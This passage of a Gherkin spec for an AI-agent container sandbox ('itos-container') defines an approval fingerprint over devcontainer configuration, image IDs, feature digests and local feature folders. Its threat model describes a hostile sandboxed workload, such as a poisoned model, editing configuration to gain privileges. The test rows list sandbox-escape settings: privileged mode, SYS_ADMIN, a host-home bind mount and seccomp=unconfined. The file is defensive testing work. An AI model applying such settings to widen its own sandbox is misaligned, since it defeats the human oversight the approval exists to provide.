    When doctor inspects before and after the effective edit "<to>"
    Then the second inspection reports changed approval and a different independently calculated fingerprint
    And its approval differences are exactly "<pointers>" with the prior and current values
    And the active approval bytes and generation are unchanged

    Examples:
      | from                            | to                                    | pointers                                                                   |
      | offline at policy version "1"   | request the allowlist api.example.com | /policy/network/allow /policy/network/mode /policy/version /profile /proxy |
      | offline at policy version "2"   | request the allowlist api.example.com | /policy/network/allow /policy/network/mode /profile /proxy                 |
      | the allowlist "api.example.com" | request offline at policy version 2   | /policy/network/allow /policy/network/mode /profile /proxy                 |
      | the allowlist "api.example.com" | request offline at policy version 1   | /policy/network/allow /policy/network/mode /policy/version /profile /proxy |
      | offline at policy version "1"   | request offline at policy version 2   | /policy/version                                                            |
      | offline at policy version "2"   | request offline at policy version 1   | /policy/version                                                            |

  # No file can change the digest, so a record from a release that bound another one stands in
  # for the release that moves the constant.
  @slice-26 @ID-APPROVAL-41 @local-engine-fixture
  Scenario: A different proxy image digest needs a new approval
    Given an approval checkout and isolated host state
    And the checkout requests the allowlist "api.example.com"
    And a seeded allowlist approval at generation "1" that bound another proxy image digest
    When itos-container runs with "doctor --json"
    Then doctor reports the independently calculated fingerprint and complete effective settings
    And doctor reports approval "changed" and names "itos container approve"
    And its approval differences are exactly "/proxy/image" with the prior and current values
    And it exits with code 0
    And the active approval bytes and generation are unchanged

  # Slice-97: the approval covers the merged devcontainer configuration, its image ID, feature
  # digests and local feature folders. Step 3 of the move onto the devcontainer CLI (the person,
  # 2026-12-04, "Go"; docs/charter.md, "The devcontainer CLI spike reported"). Its threat model
  # (guards G1 to G5) was approved by the person on 2026-12-05: "slice-97 approved".
  # Outsider: a hostile workload inside the sandbox (a poisoned model or dependency). It writes the
  # mounted checkout during one run and waits for the next. It can (1) edit devcontainer.json or a
  # feature's metadata to add privileged, capAdd, mounts or a host network; (2) leave the image tag
  # alone while the tag moves to another image; (3) change a feature reference or the lock file so
  # another feature version installs; (4) edit the install script or files of a local feature
  # folder. G1 binds the merged configuration, G2 the image ID, G3 the feature digests and the lock
  # file, G4 a digest of every local feature folder, and G5 makes a new or changed fingerprint run
  # only after a terminal yes, or stop with exit 77 when no terminal is there. itos-container.yaml's
  # settings stay in the fingerprint as today. Accepted for now: an approved configuration runs
  # with Docker's own isolation, privileged included; inputs fetched over the network (dotfiles,
  # build downloads, what a lifecycle hook fetches; hooks are bound as command text only); a
  # publisher's own registry compromised behind an unchanged digest; a checkout change between this
  # check and devcontainer up (slice-98 runs both in one command); a terminal yes is consent, not
  # authentication. The implementer may commit freely in its workspace; the host makes the landing
  # commits. Decisions below are the drafter's unless marked otherwise.
  #
  # Reading the configuration (doctor, approve and run; never --policy-only or --manifest-only):
  # After the existing policy, manifest-file, checkout, engine, cached-image and credential checks
  # pass, and before the canonical candidate is built, the product runs the devcontainer CLI found
  # on its own PATH (the person's pinned @devcontainers/cli 0.86.0, mise.toml) exactly once as
  #   devcontainer read-configuration --workspace-folder <checkout root>
  #     --config <absolute policy-selected manifest path>
  #     --include-merged-configuration --include-features-configuration
  # with stdin from /dev/null and working directory "/" (every path it gets is absolute). Its
  # environment is built from nothing: PATH and HOME copied from the product's own environment
  # when set, and DOCKER_HOST set to unix:// plus the engine endpoint the product inspected. No
  # other variable reaches it, credential variables included, so a ${localEnv:NAME} reference
  # sees no value and the CLI substitutes its stated default or the empty string: "unresolved"
  # means exactly that, and no secret reaches the output, the fingerprint or the review. slice-98
  # must run devcontainer up and exec for the approved configuration with this same environment
  # plus only the values it delivers, so what was approved is what runs. The cached-image check
  # runs first, so the CLI finds the image locally and never pulls it; OCI feature metadata is
  # fetched by the CLI over the person's network, which is the person's to allow. The call is
  # bounded by ten seconds (STANDING.md:233-235) and 1 MiB of standard output; standard error is drained up to 64 KiB
  # and never printed or stored. At the deadline the product kills the CLI's process group.
  # So doctor, approve and run now need the pinned CLI on PATH. The feat commit says so in
  # docs/CLI.md and docs/CONFIG.md, and adds to .github/workflows/e2e-claude.yml, before its
  # "Doctor and terminal approval through itos" step, the same pinned jdx/mise-action install
  # step ci.yml's engine job uses ("Install devcontainer CLI"). Without it that push-to-main job
  # would stop at devcontainer.unavailable, and pull-request CI does not run it.
  #
  # Output: one JSON object. Read mergedConfiguration (a JSON object, required) and
  # featuresConfiguration.featureSets (an array; an absent or null featuresConfiguration means no
  # feature sets). Every other member is ignored. Numbers keep their literal JSON text
  # (encoding/json with UseNumber, re-encoded as json.Number), so a number is never rounded. The
  # canonical rules above otherwise apply unchanged (sorted keys, compact Marshal, HTML escaping).
  # Each feature set's sourceInformation must be an object with string type and userFeatureId.
  # The known types and what each binds (G3, G4):
  #   oci: digest is sourceInformation.manifestDigest, which must be sha256: and 64 lowercase hex
  #     digits; the CLI reports the digest it resolved, through the lock file when one exists.
  #   file-path: a local feature folder. sourceInformation.resolvedFilePath must be an absolute,
  #     already clean path; digest is the folder digest below.
  #   direct-tarball, github-repo, local-cache: no digest the CLI reports, so digest is null and
  #     the review says the source is not pinned. A lock file entry for a tarball is still bound
  #     through the lock file's own digest.
  # Any other type, a missing or non-string member, or a malformed digest or path is
  # devcontainer.unavailable: a newer CLI with a new source kind is refused, never passed unbound.
  # Feature sets are not matched or merged: each becomes one entry, a repeated userFeatureId stays
  # as two entries, and lock file entries are never matched to ids (no key normalisation), since
  # the whole lock file is bound by its digest.
  #
  # Lock file: devcontainer-lock.json in the manifest's directory, or .devcontainer-lock.json when
  # the manifest's base name starts with a dot, as the CLI names it. It is read as the CLI reads it,
  # following symbolic links. Absent (including a dangling link) is null. Otherwise it must be a
  # regular file of at most 1 MiB, checked by stat before opening and again by fstat after, opened
  # non-blocking; lock is "sha256:" and the hex SHA-256 of its exact bytes. Anything else
  # (a directory, a named pipe, too large, unreadable) is devcontainer.lock.
  #
  # Local feature folder digest (G4), per file-path entry: R is resolvedFilePath with symbolic
  # links resolved (filepath.EvalSymlinks); R must be a directory. The folder may lie anywhere: the
  # review shows the path as the CLI gave it and R, so a folder outside the checkout is visible. The
  # walk visits every entry below R, names sorted by bytes, and follows no symbolic link below R
  # (the owner approved this, 2026-12-09, with the threat model at ID-APPROVAL-102): a link is an
  # entry of its own and what it points to is never read. Each entry is {path, type, mode, sha256}
  # and, for a link only, target: path relative to R with "/" separators, type "dir", "file" or
  # "link", mode the permission bits & 07777 as four octal digits ("0777" for a link), sha256 the
  # lowercase hex SHA-256 of a file's bytes and null for a directory or a link, target a link's
  # text as it reads. A
  # file is checked by stat, opened non-blocking and checked again by fstat (same device, inode and
  # type). The digest is "sha256:" and the hex SHA-256 of the canonical JSON array of these
  # entries in path byte order, the root itself excluded. Bounds per folder: 10000 entries, depth
  # 32 below R, 64 MiB of file bytes. devcontainer.local-feature, and no candidate, when R is not a
  # directory, an entry is a named pipe, socket or device, a link dangles or loops, an entry cannot
  # be opened or read (an unreadable directory included), an entry vanishes or changes type,
  # device or inode during the walk, or a bound is passed. Unlike the hard-link scan's soft cap
  # (slice-76), passing a bound here refuses: a partial digest would leave G4 with a hole.
  # The three bounds are not guards and stop no attack in the approved model: they are resource
  # limits on reading checkout-controlled input, accepted for now, like the CLI's ten seconds and
  # 1 MiB. Either way G4 stays complete, since the product binds a whole folder or refuses and
  # never binds part of one. The worst a workload gains from them is refusing its own next run.
  # No maintained library fits this digest: golang.org/x/mod/sumdb/dirhash hashes file names and
  # bytes only, without permission bits or directories, so "remove execute permission from
  # install.sh" and an added empty directory would not change it, and it does not follow links
  # with loop detection. The walk uses the standard library (io/fs, crypto/sha256, encoding/json).
  #
  # Where the code goes (no new slice; the stubs on this branch already have these names):
  # - internal/engine/readiness/port/devcontainer.go: the Devcontainers port, its request and
  #   result; readiness/domain calls it after the existing checks and before the candidate.
  # - internal/engine/readiness/devcontainer: the adapter that runs the CLI, reads the lock file
  #   and walks the folders (the only package here with os/exec and the folder walk); cmd wires it.
  # - internal/engine/approval/canonical: the devcontainer member, its decoding and ordering.
  # - internal/engine/approval/presentation: the Image, Feature and Lock file lines, shared by
  #   doctor, approve and run.
  # - internal/engine/manifest/domain: the caller-selected Options{Features} that doctor and
  #   approve set and run does not; manifest/reference: the tag-or-digest rule.
  # - internal/slices/run/port Consent, implemented in run's command over the terminal adapter:
  #   run publishes through the approval engine's domain.Service.Approve, the same engine service
  #   approve calls, and never imports the approve slice.
  #
  # Canonical settings gain one member under both profiles, always present in a new candidate:
  #   devcontainer:{configuration:<mergedConfiguration>, features:[{id,type,digest,path,resolved}],
  #                 lock:"sha256:<hex>"|null}
  # id is userFeatureId, type the source type, digest as above, path and resolved the folder's
  # resolvedFilePath and R for file-path and null otherwise. features is sorted by id, then type,
  # then digest (null first), then path, all by bytes. configuration depth is measured on the
  # mergedConfiguration object alone, never on the CLI's whole output: mergedConfiguration itself
  # is depth 1, each object or array inside it adds one, and depth 28 is accepted while 29 is
  # devcontainer.complexity, so the record stays inside its 32-level read bound. (The red tree's
  # stub, read.go, measures the whole output; the implementation measures mergedConfiguration.)
  # ID-APPROVAL-84's "nested 29 levels deep" is a mergedConfiguration of depth 29 by this count. A
  # record
  # written before slice-97 has no devcontainer member: it still decodes, and compares as changed
  # at /devcontainer (before null). schema stays 1, as for slice-26.
  # The image member keeps {reference,id,os,architecture}: reference is the manifest's literal
  # image text, now a tag or a digest or both (slice-92 folds in here), and id the inspected
  # image ID (G2). A name with neither tag nor digest stays manifest.image. The worker is created
  # from the approved image ID as today, never from the tag.
  # Differences recurse into /devcontainer/configuration like any map, so a feature that adds
  # privileged is /devcontainer/configuration/privileged; arrays (capAdd, mounts, features) are one
  # value. Numbers compare by literal text, so a respelled number is a difference (domain and
  # canonical unit tests hold this; no scenario row does).
  #
  # Manifest restrictions during step 3: doctor and approve accept a features object in the
  # manifest file (any options; manifest.unsupported no longer applies at /features), because the
  # CLI is now the parser of what a feature contributes. This is a rule of doctor's and approve's
  # manifest check, so it holds in every mode of theirs, doctor --manifest-only included (which
  # still runs no CLI). Every other restricted-profile rule (unsupported keys, interpolation,
  # reserved names, metadata, workspace, identity) stays until slice-98 and T-121 replace the
  # engine path. run keeps refusing any features member as manifest.unsupported at /features,
  # an empty {} included, exactly as today, because today's engine path installs no feature;
  # slice-98 lifts that. So the merged configuration can differ from the file only through what
  # features and image metadata contribute, which is exactly the way attack 1 adds privileged
  # today. The image reference rule (a tag, a digest or both) is the shared validator's, so it
  # holds for doctor, approve and run in every mode alike.
  # Supersession in manifest.feature and the docs (feat commit, not this spec; name each in the
  # feat commit body): ID-MANIFEST-07 loses its `features | {}` row, since doctor --manifest-only
  # now accepts it (run's refusal of it is unchanged and is today's code path). ID-MANIFEST-09
  # loses its `"registry.example/worker:latest"` row, since a tag is now valid, and its title
  # becomes "Refuse an image that is not a valid tagged or digest-pinned reference"; its other
  # rows, "registry.example/worker" (neither tag nor digest) included, still refuse. docs/CONFIG.md's
  # `image` row (it says "Required pinned string") says a tag, a digest or both, and that the
  # approval binds the image ID the reference resolves to; its features text says doctor and
  # approve accept a features object while run refuses one until slice-98.
  #
  # Review and display (G2, G3, G4): plain doctor, bare approve's review before y/N and run's
  # review (below) add these lines after the effective settings, each value escaped as the rest:
  #   Image: <reference> resolves to <id>
  #   Feature: <id> (<type>) <digest>
  #   Feature: <id> (file-path) <digest>, folder <path> resolves to <resolved>
  #   Feature: <id> (<type>) not pinned: its content can change behind this reference
  #   Lock file: <digest>        or        Lock file: none
  # one Feature line per entry, in the canonical order. Doctor's JSON carries them only inside
  # effective, as for every other member.
  #
  # Rules (doctor, approve and run, plain and JSON, with the existing problem shape; the subject is
  # the manifest path, or the folder's path as the CLI gave it, never output bytes):
  #   devcontainer.unavailable = 3: the CLI is not on PATH, cannot start, exits nonzero, passes its
  #     deadline, prints no JSON object, or answers in a shape above it does not know.
  #   devcontainer.complexity = 2: output over 1 MiB, mergedConfiguration deeper than 28, or a candidate
  #     whose record would pass the 1 MiB record bound.
  #   devcontainer.local-feature = 2: a local feature folder cannot be read completely, as above.
  #   devcontainer.lock = 2: the lock file is present but not a readable regular file of 1 MiB.
  # Each refusal leaves no candidate, record or frozen input and makes no engine mutation.
  # --fingerprint is unchanged: it still approves an offline candidate without a terminal for the
  # trusted host user, and still refuses every network or credential grant (STANDING.md:177). It
  # is not a route for the workload, which cannot run commands on the host.
  #
  # Fixture handoff (all slice-97 steps are NEW; everything else is reused):
  # - Where the fake lives: setUp (steps_test.go) makes a second scratch folder for every scenario,
  #   w.devcontainerDir = os.MkdirTemp("", "itos-container-devcontainer-"), OUTSIDE w.dir, and the
  #   after hook removes it. So doctorTree(w.dir), and with it "the approval checkout and host state
  #   are unchanged", "the checkout and host control state are unchanged" and the credential tree,
  #   never see the fake, its report or its journal. The folder holds exactly three files:
  #   "devcontainer" (a copy of a fake Go program the harness builds once per suite), report.json
  #   and journal. A world literal a fixture builds copies the field, as it copies coverdir.
  # - How it is found first: w.env() prepends w.devcontainerDir to the PATH it returns, after every
  #   overlay (policyEnv, manifestEnv, doctorEnv) has set its own PATH, so it is first whatever a
  #   fixture put there: the doctor fixture's host/bin, the policy fixture's bin-only PATH, and
  #   offlineHostMarkers' slice-10-host-bin plus the caller's PATH (offline_runtime_steps_test.go:86)
  #   alike. withEnv, approvalMode and the terminal runners all start from w.env(), so every product
  #   child gets it. "devcontainer" joins hiddenAlways (steps_test.go), so callerPath never offers
  #   the machine's own CLI either, and the offline override's raw os.Getenv("PATH") is shadowed by
  #   the prepended fake. "the devcontainer CLI is not on PATH" (ID-APPROVAL-83) empties the folder.
  # - The PATH-tool sentinels stop using the trusted CLI's name: "devcontainer" (and its ".exe"
  #   alias) leaves the name lists of doctorSentinels (doctor_checkout_test.go:229), the manifest
  #   sentinels (manifest_fixture_test.go:177), installPolicySentinels (policy_steps_test.go:343) and
  #   TestPolicySentinelsKeepIndependentFilesAndRecorders. The fake writes nothing to any recorder.
  #   So "no executable marker was created" and "no inspection helper sentinel was executed" now
  #   mean: no untrusted checkout or host helper ran; the trusted CLI may have run once. Their
  #   text and other names stay; they do not count the CLI's calls (ID-APPROVAL-73 does). This keeps
  #   ID-DOCTOR-08, -09, -28 (doctor.feature:831's rows) and -35, ID-HARDLINK-01, ID-APPROVAL-28 and
  #   ID-RUN-08, -09, -11, -12, -13, -14, -17 and -19 passing after the CLI call lands; a product
  #   that ran a checkout-selected helper still fails them.
  # - The fake finds its report and journal beside its own executable through os.Executable (the
  #   product passes it no variable for them): it appends one record of its argv, working
  #   directory, sorted environment names and DOCKER_HOST's value (no other value) to the journal,
  #   then prints the report's stdout bytes and exits with the report's code. The default report is
  #   {"configuration":{},"mergedConfiguration":{},"featuresConfiguration":{"featureSets":[]}}, so
  #   today's scenarios keep their difference lists. approvalOracle and every other independent
  #   oracle that seeds or compares an approval add devcontainer:{configuration:<the report's
  #   mergedConfiguration>, features:<from the report and the fixture's folders>, lock:<digest of
  #   the fixture's lock bytes or null>}, computed without production code.
  # - "the devcontainer CLI merges <member> as <json>" sets that member of the report's
  #   mergedConfiguration. "the devcontainer CLI reports the feature sources:" writes one feature
  #   set per row (id, type, digest or path) and, for an oci or file-path row, adds the id to the
  #   manifest's features object, which today's manifest check refuses. "the checkout holds the
  #   local feature folder "<rel>"" creates <rel> holding exactly three entries:
  #   devcontainer-feature.json, an executable install.sh, and a symbolic link lib.sh whose target
  #   is the absolute path of the checkout file tools/feature-lib.sh, which it also writes (fixed
  #   bytes, outside the folder). It adds the folder to the manifest's features and reports it as a
  #   file-path set with the absolute path. The link exists before the first inspection, so
  #   ID-APPROVAL-81's link row changes only the target's bytes; an absolute target keeps the link
  #   live in the "copy" row's copy. "the checkout holds the lock file" writes fixed lock bytes
  #   beside the manifest.
  #   "the approval manifest names its image by the tag "<tag>"" writes that reference and serves
  #   the fixture image under it. "the caller's environment sets "<name>" to "<value>"" adds one
  #   variable to the product's environment. These Givens assert nothing.
  # - "doctor inspects before and after the devcontainer change "<change>"" is
  #   approvalTwoInspections with a new edit vocabulary: each row below names one edit, applied
  #   between the two doctor --json runs, to the report, the folder or the lock file. "rewrite the
  #   bytes of the checkout file the folder's link points to" rewrites tools/feature-lib.sh in place
  #   with other bytes of the same length and mode, and touches neither lib.sh nor anything else in
  #   the folder, so a product that hashes link names or targets without following them reports
  #   no change and fails.
  # - "the local feature folder <defect>" makes one defect inside the fixture's folder ("holds
  #   10001 entries" adds 9998 empty files to its three entries, one past the 10000 bound);
  #   "the devcontainer CLI <fault>" sets the report or removes the fake from PATH; "the
  #   devcontainer inputs have the defect "<defect>"" does either, or writes the lock file's defect.
  #   The named pipe is made with mkfifo and nothing ever opens it for writing, so a product that
  #   opens it blocking hangs and fails at the harness deadline.
  #   The unreadable directory must sit where the checkout check cannot reach it: that check
  #   (independentFiles, internal/engine/readiness/disk/links.go) walks the whole checkout without
  #   following links, refuses a directory it cannot open as checkout.unavailable (exit 3), and
  #   runs before the folder walk. So "is a link to a copy outside the checkout holding a directory
  #   its owner cannot read" copies the folder's three entries (lib.sh still an absolute link to
  #   tools/feature-lib.sh) into a third scratch folder, w.featureCopyDir =
  #   os.MkdirTemp("", "itos-container-feature-copy-"), outside w.dir and w.devcontainerDir. It
  #   adds there a directory "private" holding one empty file, sets that directory's mode to 0000,
  #   and replaces .devcontainer/local-tool with a symbolic link to the copy. The report keeps
  #   the folder's checkout path, so R resolves into the copy, and the folder walk reaches
  #   "private" and cannot open it. The after hook, before it removes w.dir, sets "private" back to
  #   0700 and removes w.featureCopyDir, whatever the row's outcome. A product that stops the walk
  #   at the link, or skips an unreadable directory, reports no problem and fails the row.
  # - "the devcontainer CLI was called once with the read-configuration arguments for the
  #   checkout" reads the journal: exactly one record, the argv above with the fixture's absolute
  #   paths, working directory "/". "the devcontainer CLI saw exactly the environment names
  #   "<names>"" compares the sorted names, and DOCKER_HOST with the fixture socket's URL.
  # - "the review before its prompt names the requested image tag and the inspected image ID on one
  #   Image line" and "its standard output names ..." read the transcript or stdout for the line.
  # - "its standard output says the feature "<id>" is not pinned" reads the Feature line.
  # - "doctor reports devcontainer member <pointer> as <json>" reads the last JSON's effective at
  #   that pointer and compares it with the JSON value given; "the first inspection reports ..."
  #   does the same for the first of two inspections. "the first inspection reports one file-path
  #   feature "<id>" with the independently calculated folder digest" recomputes the folder digest
  #   from the fixture's files by the rule above. "the second inspection's fingerprint differs from
  #   the first only at "<pointer>"" compares the two fingerprints and the two effective objects.
  # Red first: today the product runs no CLI and its decoder refuses a record holding a
  # devcontainer member, so a seeded approval is approval.state.invalid and a fresh candidate
  # lacks the member; each scenario fails at its first Then that reads the outcome. A Given that
  # adds features or a tag makes today's doctor refuse manifest.unsupported or manifest.image.
  #
  # Done when, each failing before and passing after (with @wip removed, as AGENTS.md says;
  # ID-APPROVAL-88 runs in CI's engine tier only):
  # ```
  # go test ./features -count=1 -timeout=20m -scenarios='^@ID-APPROVAL-73$'
  # go test ./features -count=1 -timeout=20m -scenarios='^@ID-APPROVAL-74$'
  # go test ./features -count=1 -timeout=20m -scenarios='^@ID-APPROVAL-75$'
  # go test ./features -count=1 -timeout=20m -scenarios='^@ID-APPROVAL-76$'
  # go test ./features -count=1 -timeout=20m -scenarios='^@ID-APPROVAL-77$'
  # go test ./features -count=1 -timeout=20m -scenarios='^@ID-APPROVAL-78$'
  # go test ./features -count=1 -timeout=20m -scenarios='^@ID-APPROVAL-79$'
  # go test ./features -count=1 -timeout=20m -scenarios='^@ID-APPROVAL-80$'
  # go test ./features -count=1 -timeout=20m -scenarios='^@ID-APPROVAL-81$'
  # go test ./features -count=1 -timeout=20m -scenarios='^@ID-APPROVAL-82$'
  # go test ./features -count=1 -timeout=20m -scenarios='^@ID-APPROVAL-83$'
  # go test ./features -count=1 -timeout=20m -scenarios='^@ID-APPROVAL-84$'
  # go test ./features -count=1 -timeout=20m -scenarios='^@ID-APPROVAL-85$'
  # go test ./features -count=1 -timeout=20m -scenarios='^@ID-APPROVAL-86$'
  # go test ./features -count=1 -timeout=20m -scenarios='^@ID-APPROVAL-87$'
  # go test ./features -count=1 -timeout=20m -scenarios='^@ID-APPROVAL-88$'
  # ```

  @slice-97 @ID-APPROVAL-73 @local-engine-fixture
  Scenario: Doctor reads the configuration through the devcontainer CLI with no credential in its environment
    Given an approval checkout and isolated host state
    And the caller's environment sets "CLAUDE_CODE_OAUTH_TOKEN" to "itos-marker-97"
    And the devcontainer CLI merges "privileged" as true
    When itos-container runs with "doctor --json"
    Then doctor reports the independently calculated fingerprint and complete effective settings
    And doctor reports devcontainer member "/devcontainer/configuration/privileged" as true
    And the devcontainer CLI was called once with the read-configuration arguments for the checkout
    And the devcontainer CLI saw exactly the environment names "BUILDX_NO_DEFAULT_ATTESTATIONS DOCKER_HOST HOME PATH"
    And its standard output does not say "itos-marker-97"
    And it exits with code 0
    And the approval checkout and host state are unchanged

  # G1, attack 1: what a feature or the image metadata merges in is what the person approves.
  @slice-97 @ID-APPROVAL-74 @local-engine-fixture
  Scenario Outline: A change the devcontainer CLI merges into the configuration needs a new approval
    Given an approval checkout and isolated host state
    And a seeded matching approval at generation "1"
    When doctor inspects before and after the devcontainer change "<change>"
    Then the second inspection reports changed approval and a different independently calculated fingerprint
    And its approval differences are exactly "<pointer>" with the prior and current values
    And the active approval bytes and generation are unchanged

    Examples:
      | change                                                   | pointer                                 |
      | merge privileged true                                    | /devcontainer/configuration/privileged  |
      | merge capAdd with SYS_ADMIN                              | /devcontainer/configuration/capAdd      |
      | merge a bind mount of the host home directory            | /devcontainer/configuration/mounts      |
      | merge securityOpt seccomp=unconfined                     | /devcontainer/configuration/securityOpt |

  @slice-97 @ID-APPROVAL-75 @local-engine-fixture
  Scenario: Reordered and reformatted CLI output keeps one approval
    Given an approval checkout and isolated host state
    And the devcontainer CLI merges "hostRequirements" as {"cpus": 2, "memory": "4gb"}
    And a seeded matching approval at generation "1"
    When doctor inspects before and after the devcontainer change "reorder the CLI output's keys and add whitespace"
    Then both inspections report matching approval and identical independently calculated fingerprints
    And the active approval bytes and generation are unchanged

  # G2, attack 2. slice-92 folds in: a tag is accepted and the approval binds the ID it resolves to.
  @slice-97 @ID-APPROVAL-76 @local-engine-fixture
  Scenario: A moved image tag needs a new approval
    Given an approval checkout and isolated host state
    And the approval manifest names its image by the tag "registry.example/team/dev:1"
    And a seeded matching approval at generation "1"
    When doctor inspects before and after the effective edit "observe another config digest for the image"
    Then the second inspection reports changed approval and a different independently calculated fingerprint
    And its approval differences are exactly "/image/id" with the prior and current values
    And the active approval bytes and generation are unchanged

  @slice-97 @ID-APPROVAL-77 @local-engine-fixture
  Scenario: The review shows the image tag and the image ID it resolves to before a yes stores approval
    Given an approval checkout and isolated host state
    And the approval manifest names its image by the tag "registry.example/team/dev:1"
    When bare approve runs at a terminal and receives "y" after the review
    Then the transcript shows all effective settings and the worker's restrictions before exactly one y/N prompt
    And the review before its prompt names the requested image tag and the inspected image ID on one Image line
    And the sole active approval is the exact candidate at generation "1" in protected host state
    And it exits with code 0

  # G3, attack 3: a moved feature tag or an edited lock file changes what installs.
  @slice-97 @ID-APPROVAL-78 @local-engine-fixture
  Scenario Outline: A changed feature digest or lock file needs a new approval
    Given an approval checkout and isolated host state
    And the devcontainer CLI reports the feature sources:
      | id                                     | type | digest or path |
      | ghcr.io/devcontainers/features/node:1  | oci  | sha256:1111111111111111111111111111111111111111111111111111111111111111 |
    And the checkout holds the lock file
    And a seeded matching approval at generation "1"
    When doctor inspects before and after the devcontainer change "<change>"
    Then the second inspection reports changed approval and a different independently calculated fingerprint
    And its approval differences are exactly "<pointer>" with the prior and current values
    And the active approval bytes and generation are unchanged

    Examples:
      | change                                                | pointer                |
      | resolve the OCI feature to another manifest digest    | /devcontainer/features |
      | change the OCI feature reference to node:2            | /devcontainer/features /manifest/configuration/features/ghcr.io~1devcontainers~1features~1node:2 |
      | change one byte of the lock file                      | /devcontainer/lock     |
      | remove the lock file                                  | /devcontainer/lock     |

  # How each source kind is bound, and repeated ids. The oracle computes the whole entry list.
  @slice-97 @ID-APPROVAL-79 @local-engine-fixture
  Scenario Outline: Each feature source is bound by its kind
    Given an approval checkout and isolated host state
    And the devcontainer CLI reports the feature sources:
      | id      | type   | digest or path   |
      | <id>    | <type> | <digest or path> |
      | <id2>   | <type2>| <digest2>        |
    When itos-container runs with "doctor --json"
    Then doctor reports the independently calculated fingerprint and complete effective settings
    And doctor reports devcontainer member "/devcontainer/features/0/digest" as <first digest>
    And it exits with code 0

    Examples:
      | id                                    | type           | digest or path | id2                                   | type2 | digest2 | first digest |
      | https://example.invalid/tool.tgz      | direct-tarball |                | ghcr.io/devcontainers/features/go:1   | oci   | sha256:2222222222222222222222222222222222222222222222222222222222222222 | "sha256:2222222222222222222222222222222222222222222222222222222222222222" |
      | owner/repo/tool@v1                    | github-repo    |                | ghcr.io/devcontainers/features/go:1   | oci   | sha256:2222222222222222222222222222222222222222222222222222222222222222 | "sha256:2222222222222222222222222222222222222222222222222222222222222222" |
      | ghcr.io/devcontainers/features/go:1   | oci            | sha256:3333333333333333333333333333333333333333333333333333333333333333 | ghcr.io/devcontainers/features/go:1   | oci   | sha256:2222222222222222222222222222222222222222222222222222222222222222 | "sha256:2222222222222222222222222222222222222222222222222222222222222222" |
      | node                                  | local-cache    |                | owner/repo/tool@v1                    | github-repo |   | null |

  @slice-97 @ID-APPROVAL-80 @local-engine-fixture
  Scenario: Plain doctor says which features are pinned and which are not
    Given an approval checkout and isolated host state
    And the devcontainer CLI reports the feature sources:
      | id                                    | type           | digest or path |
      | https://example.invalid/tool.tgz      | direct-tarball |                |
      | ghcr.io/devcontainers/features/go:1   | oci            | sha256:2222222222222222222222222222222222222222222222222222222222222222 |
    When itos-container runs with "doctor"
    Then its standard output says "Feature: ghcr.io/devcontainers/features/go:1 (oci) sha256:2222222222222222222222222222222222222222222222222222222222222222"
    And its standard output says the feature "https://example.invalid/tool.tgz" is not pinned
    And its standard output says "Lock file: none"
    And it exits with code 0

  # G4, attack 4: the folder's files are not in the merged configuration, so their digest is.
  @slice-97 @ID-APPROVAL-81 @local-engine-fixture
  Scenario Outline: An edit to a local feature folder needs a new approval
    Given an approval checkout and isolated host state
    And the checkout holds the local feature folder ".devcontainer/local-tool"
    And a seeded matching approval at generation "1"
    When doctor inspects before and after the devcontainer change "<change>"
    Then the second inspection reports changed approval and a different independently calculated fingerprint
    And its approval differences are exactly "/devcontainer/features" with the prior and current values
    And the active approval bytes and generation are unchanged

    Examples:
      | change                                                                  |
      | append one line to install.sh                                           |
      | add an empty file beside install.sh                                     |
      | remove execute permission from install.sh                               |
      | rename install.sh to setup.sh                                           |
      | replace the folder with a link to a copy holding an edited install.sh   |

  @slice-97 @ID-APPROVAL-82 @local-engine-fixture
  Scenario Outline: A local feature folder that cannot be read completely is refused
    Given an approval checkout and isolated host state
    And the checkout holds the local feature folder ".devcontainer/local-tool"
    And the local feature folder <defect>
    When itos-container runs with "<command> --json"
    Then it reports approval problem "devcontainer.local-feature" with exit 2
    And no approval record or frozen input is produced
    And no engine mutation or image acquisition was attempted

    Examples:
      | defect                                                                             | command |
      | holds a named pipe                                                                 | doctor  |
      | is a link to a copy outside the checkout holding a directory its owner cannot read | doctor  |
      | is replaced by a regular file                                                      | doctor  |
      | holds 10001 entries                                                                | doctor  |
      | holds a named pipe                                                                 | approve |

  @slice-97 @ID-APPROVAL-83 @local-engine-fixture
  Scenario Outline: A devcontainer CLI that fails or answers in an unknown shape is refused
    Given an approval checkout and isolated host state
    And the devcontainer CLI <fault>
    When itos-container runs with "<command> --json"
    Then it reports approval problem "devcontainer.unavailable" with exit 3
    And no approval record or frozen input is produced
    And no engine mutation or image acquisition was attempted

    Examples:
      | fault                                                 | command |
      | is not on PATH                                        | doctor  |
      | exits with code 1                                     | doctor  |
      | prints text that is not a JSON object                 | doctor  |
      | omits mergedConfiguration                             | doctor  |
      | reports a feature source of type "git-sparse"         | doctor  |
      | reports a local feature at a relative path            | doctor  |
      | reports an OCI digest with 63 hexadecimal digits      | doctor  |
      | exits with code 1                                     | approve |

  @slice-97 @ID-APPROVAL-84 @local-engine-fixture
  Scenario Outline: An oversized configuration or an unreadable lock file is refused
    Given an approval checkout and isolated host state
    And the devcontainer inputs have the defect "<defect>"
    When itos-container runs with "doctor --json"
    Then it reports approval problem "<rule>" with exit 2
    And no approval record or frozen input is produced
    And no engine mutation or image acquisition was attempted

    Examples:
      | defect                                                 | rule                      |
      | the CLI prints 1048577 bytes of valid JSON             | devcontainer.complexity   |
      | the CLI merges a configuration nested 29 levels deep   | devcontainer.complexity   |
      | the lock file is a directory                           | devcontainer.lock         |
      | the lock file is a named pipe                          | devcontainer.lock         |
      | the lock file holds 1048577 bytes                      | devcontainer.lock         |

  # The rule's third case: the CLI's output is valid, within its own 1 MiB bound and not too deep, but
  # the canonical settings built from it pass the 1 MiB less 256 bytes a record may hold, so no record
  # could ever store them. Doctor refuses with devcontainer.complexity and exit 2, as for the others.
  @slice-97 @ID-APPROVAL-122 @local-engine-fixture
  Scenario: A valid configuration whose approval settings would pass the record bound is refused
    Given an approval checkout and isolated host state
    And the devcontainer inputs have the defect "the CLI merges a valid configuration whose approval settings pass the record bound"
    When itos-container runs with "doctor --json"
    Then it reports approval problem "devcontainer.complexity" with exit 2
    And no approval record or frozen input is produced
    And no engine mutation or image acquisition was attempted

  # The real pinned CLI, so the shapes read above are the CLI's and not only the fake's. Guarded
  # Linux amd64 native Docker CI only (T-120 installs the CLI there), with the cached engine
  # fixture image by its digested reference and no network: the feature is local and the image is
  # cached. New Givens: "an engine approval checkout on the native engine" is the approval checkout
  # with DOCKER_HOST at the native daemon and the real CLI's whole runtime on the product's PATH,
  # since the product hands the CLI only that PATH (above) and the CLI starts node and, for
  # read-configuration, runs the docker program by name. The Given resolves three programs on the
